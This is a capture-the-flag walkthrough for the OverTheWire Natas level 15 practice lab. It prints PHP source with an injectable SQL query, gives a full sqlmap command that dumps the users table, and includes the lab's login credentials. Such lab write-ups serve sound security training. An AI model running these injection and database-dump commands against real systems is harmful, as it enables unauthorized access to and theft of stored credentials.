**Level info**
**URL** : http://natas15.natas.labs.overthewire.org/
**username** : natas15
**password** : SdqIqBsFcz3yotlNYErZSZwblkm0lrvx

**Previous level** : [[Natas 14 → 15 Walkthrough]]

After logging in, the main page should look like this:

![[natas15 main.png]]

We see a username and a password input boxes. To understand the vulnerability we first need to look at the source code :

```php
<?php

/*
CREATE TABLE `users` (
  `username` varchar(64) DEFAULT NULL,
  `password` varchar(64) DEFAULT NULL
);
*/

if(array_key_exists("username", $_REQUEST)) {
    $link = mysqli_connect('localhost', 'natas15', '<censored>');
    mysqli_select_db($link, 'natas15');
    
    $query = "SELECT * from users where username=\"".$_REQUEST["username"]."\"";
    if(array_key_exists("debug", $_GET)) {
        echo "Executing query: $query<br>";
    }
    $res = mysqli_query($link, $query);
    if($res) {
    if(mysqli_num_rows($res) > 0) {
        echo "This user exists.<br>";
    } else {
        echo "This user doesn't exist.<br>";
    }
    } else {
        echo "Error in query.<br>";
    }
    mysqli_close($link);
} else {
?>

<? } ?>
```


> [!info] Same code as the previous level
>Firstly the code looks if the username exists in the $_REQUEST. 
>Then it connects to a MySQL database in localhost, with the the credentials username : natas15 and the password is censored. 
>It establishes the connection with the database with mysqli_connect().
>Then it selects the database with mysqli_select_db. 
>Then if ?debug exists in the URL it prints the query. 
> 

Then the `query` is sent to the database and is stored in `$res` which is a [boolean](https://www.php.net/manual/en/language.types.boolean.php) with the value of either `true` or `false`.
If `$res` is true then the page refreshes and prints `This user exists`, if `$res` is false then the page refreshes and prints `This user doesn't exist`, otherwise it prints `Error in query`.
The `mysqli_close($link)`  is used to close the connection with the database to free up resources.
Then there is an `else` that's empty. It does nothing when there is something else happening. 

I decided to use a tool in the terminal to scan the database so as to find the login credentials and make my life easier.

The tool is called [sqlmap](https://sqlmap.org/) and its an automatic SQL injection and database takeover tool. After reading the documentation the flags i will use are :

-  -u flag is used to specify the URL
-  --data flag is used to specify the data sent to the POST request
-  --auth-type specifies the authentication type
-  --auth-cred specifies the authentication credentials
-  --level is used to specify the level of tests to perform
-  --risk is used for the risk of the test to perform
-  --dbms is used to force back-end DBMS to provided value (ex. mysql)
-  -D specifies the name of the database
-  -T specifies the the name of the table
-  --dump-all is used to dump all the data entry in the table

The whole command should look like this :

```bash
sqlmap -u http://natas15.natas.labs.overthewire.org --data=username=natas16 --auth-type=basic --auth-cred=natas15:SdqIqBsFcz3yotlNYErZSZwblkm0lrvx --level=5 --risk=3 --dbms=mysql -D natas15 -T users --dump-all
```

After we write and enter the command to the terminal we will be asked :

- do you want to (re)try too find proper UNION column types with fuzzy test? [y/N] 
-  injection not exploitable with NULL values. Do you want to try with a random integer value for option '--union-char'? [Y/n]
- injection not exploitable with NULL values. Do you want to try with a random integer value for option '--union-char'? [Y/n] 
- POST parameter 'username' is vulnerable. Do you want to keep testing the others (if any)? [y/N] 
- it is recommended to perform only basic UNION tests if there is not at least one other (potential) technique found. Do you want to reduce the number of requests? [Y/n] 

To all we answer yes by typing `y` and then hitting `enter`.

So we let the tool work its magic and we can go grab a coffee.

After it finishes the end result should look like this:

![[natas15 sqlmap final.png]]

And there you have it. Enjoy the next level.